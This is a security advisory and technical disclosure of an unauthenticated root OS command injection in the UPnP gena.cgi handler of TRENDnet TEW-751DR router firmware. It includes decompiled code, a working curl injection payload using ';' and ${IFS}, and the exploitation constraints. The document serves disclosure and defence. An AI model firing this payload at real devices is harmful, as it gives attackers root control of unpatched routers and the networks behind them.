# [CVE-2026-156588] TRENDnet TEW-751DR 1.03B03 OS Command Injection (CWE-78)

## VulDB Submission Fields

- Vendor: TRENDnet
- Product: TEW-751DR
- Version or Commit: 1.03B03
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/trendnet-tew-751dr/01-upnp-gena-cgi-command-injection
- Description:

```
A command injection vulnerability was discovered in TRENDnet TEW-751DR firmware v1.03B03, the latest and final version published on the vendor support page (product end-of-life since 2011). The UPnP GENA subscription handler /gena.cgi (function at 0x0040ec1c of the multi-call binary /htdocs/cgibin) copies the 'service' query parameter from the undecoded REQUEST_URI without any sanitization or authentication check, and unconditionally embeds it into a shell command string registered via xmldbc_timer as "NOTIFY:0:sh /var/run/<service>_<pid>.sh". The device shell (msh) treats ';' as a command separator even inside double quotes, so an unauthenticated attacker on the LAN can execute arbitrary OS commands as root by sending a crafted SUBSCRIBE request to TCP port 49152 (UPnP is enabled by default). Reproduction: curl -g -X SUBSCRIBE 'http://<router>:49152/gena.cgi?service=POC;touch${IFS}/tmp/POC_MARK;' -H 'NT: upnp:event' -H 'CALLBACK: <http://<callback-host>:8080/x>' returns 200 OK with a valid SID and creates /tmp/POC_MARK owned by root within one second; a URL-encoded (%3b) control payload is accepted but not executed, confirming the mechanism. Exploitation requires the request line to contain a literal ';' (mathopd does not URL-decode REQUEST_URI) and ${IFS} in place of spaces. This issue is distinct from CVE-2022-33007 (stack overflow in the same component, CWE-787), from CVE-2024-42813 (service field buffer overflow on TEW-752DRU), from CVE-2022-37053 (command injection via the PHP-layer /htdocs/upnpinc/gena.php on TEW733GR), and from CVE-2026-108804 (authenticated injection in pigwidgeon.cgi). The vendor has declared the product end-of-life and will not provide a patch. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

# CVE-2026-156588: Unauthenticated OS Command Injection in UPnP GENA `gena.cgi` (`service` parameter) on TRENDnet TEW-751DR

## Summary

An OS command injection vulnerability was discovered in TRENDnet TEW-751DR firmware v1.03B03. The UPnP GENA event-subscription endpoint `/gena.cgi` (TCP port 49152, enabled by default on the LAN side) passes the `service` query parameter **without any sanitization** into a shell command string that is executed with **root** privileges. Any unauthenticated attacker with network access to the LAN interface can execute arbitrary OS commands and fully compromise the device.

## Affected Product

- Vendor: TRENDnet
- Product: TEW-751DR (N300 Wireless Router)
- Firmware: v1.03B03 — the latest (final) version published on the vendor's official support page. The product was declared end-of-life by TRENDnet in 2011; no patch will be released. Sibling models sharing the same Alpha Networks codebase (TEW-752DRU, TEW733GR) are expected to be affected by the same code path.

## Vulnerability Details

- Type: OS Command Injection (CWE-78)
- Root cause:

`genacgi_main()` (in the multi-call binary `/htdocs/cgibin`, invoked as `gena.cgi`) extracts everything after `?service=` from the **undecoded** `REQUEST_URI` and passes it to the subscription handler at `0x0040ec1c` with no validation and no authentication check:

```c
/* genacgi_main @ 0x0040f008 — decompiled */
iVar3 = strchr(REQUEST_URI, '?');
if (strncmp(iVar3, "?service=", 9) == 0 && strcasecmp(REQUEST_METHOD, "SUBSCRIBE") == 0)
 FUN_0040ec1c(iVar3 + 9); /* service value, no length/charset check, no auth */
```

The handler then **unconditionally** registers a timer whose command string embeds the attacker-controlled `service` value verbatim:

```c
/* FUN_0040ec1c @ 0x0040ec1c — decompiled */
sprintf(buf, "...SERVICE=%s...SHELL_FILE=%s/%s_%d.sh", service, ..., "/var/run", service, pid);
xmldbc_ephp(0, 0, buf, stdout); /* builds the notify shell file */
sprintf(buf, "NOTIFY:0:sh %s/%s_%d.sh", "/var/run", service, getpid());
xmldbc_timer(0, 0, buf); /* ★ injection sink — unconditional */
```

When the timer fires, the device shell (`msh`, BusyBox 1.14.1 flavor used by this platform) executes `sh /var/run/<service>_<pid>.sh`. `msh` treats `;` as a command separator **even inside double quotes** (non-POSIX behavior, also the basis of CVE-2026-108804 on this platform). With

```
service = POC;touch${IFS}/tmp/POC_MARK;
```

the timer command becomes three shell commands, the middle of which is attacker-controlled:

1. `sh /var/run/POC` (fails, harmless)
2. `touch /tmp/POC_MARK` (executed as **root**)
3. `_<pid>.sh` (fails, harmless)

The injection therefore works **regardless of whether the notify shell file is ever created**, and does not require the `service` value to be one of the six legitimate UPnP service names.

Exploitation constraints verified on the live system:

- The request line must contain a **literal `;`** — mathopd does not URL-decode `REQUEST_URI` (`%3b` payloads do not trigger).
- Spaces in commands are substituted with `${IFS}` (spaces are not allowed in a request line).
- A trailing `#` comment is not required; the appended `_<pid>.sh` simply becomes a harmless failing command.

## Proof of Concept (non-destructive)

Environment: UPnP enabled (factory default), no credentials needed.

```console
$ curl -g -sS --max-time 10 -X SUBSCRIBE \
 'http://<host>:49152/gena.cgi?service=POC;touch${IFS}/tmp/GENA_POC_MARK;' \
 -H 'NT: upnp:event' \
 -H 'TIMEOUT: Second-600' \
 -H 'CALLBACK: <http://<callback-host>:8080/x>'
```

Observed response (the malicious subscription is accepted as a perfectly valid one):

```
HTTP/1.1 200 OK
Server: Linux, UPnP/1.0, TEW-751DR Ver 1.03
SID: uuid:D40BCD33-74F5-2E0B-6BFC-5E4E8D23FD4E
TIMEOUT: Second-600
```

Within ~1 second, `/tmp/GENA_POC_MARK` is created, owned by **root**. A control payload using URL-encoded metacharacters (`service=POC%3btouch${IFS}/tmp/NOPE%3b%23`) is also accepted (HTTP 200 + SID) but creates **no** marker — confirming the literal-`;` requirement and ruling out false positives. A ready-to-run script is provided in [poc.sh](poc.sh).

The PoC only creates an empty file in the volatile `/tmp` filesystem; it changes no configuration and leaves nothing persistent.

## Impact

- Attacker: any host on the LAN (including via CSRF-style NAT pinning / malicious web page scenarios that can reach the router's LAN address); no authentication, no user interaction.
- Consequences: arbitrary OS command execution as root — read/change any configuration, harvest credentials, enable the factory telnet backdoor (see the sibling disclosure in this repository), flash modified firmware, or pivot into the internal network.

## CVSS 3.1

`CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` — **8.8 (High)**

Pre-authentication remote code execution as root from the adjacent (LAN) network. WAN exposure was not observed (UPnP binds to LAN interfaces only), hence AV:A.

## Discovery

Reported to the vendor through the coordinated disclosure process; the product is end-of-life and TRENDnet declined to test/patch the related CVE-2026-108804, citing the 2011 end-of-life. The vulnerability is tracked as CVE-2026-156588 (VDB-462550).

## Proof of Concept

See the poc file(s) in this directory.
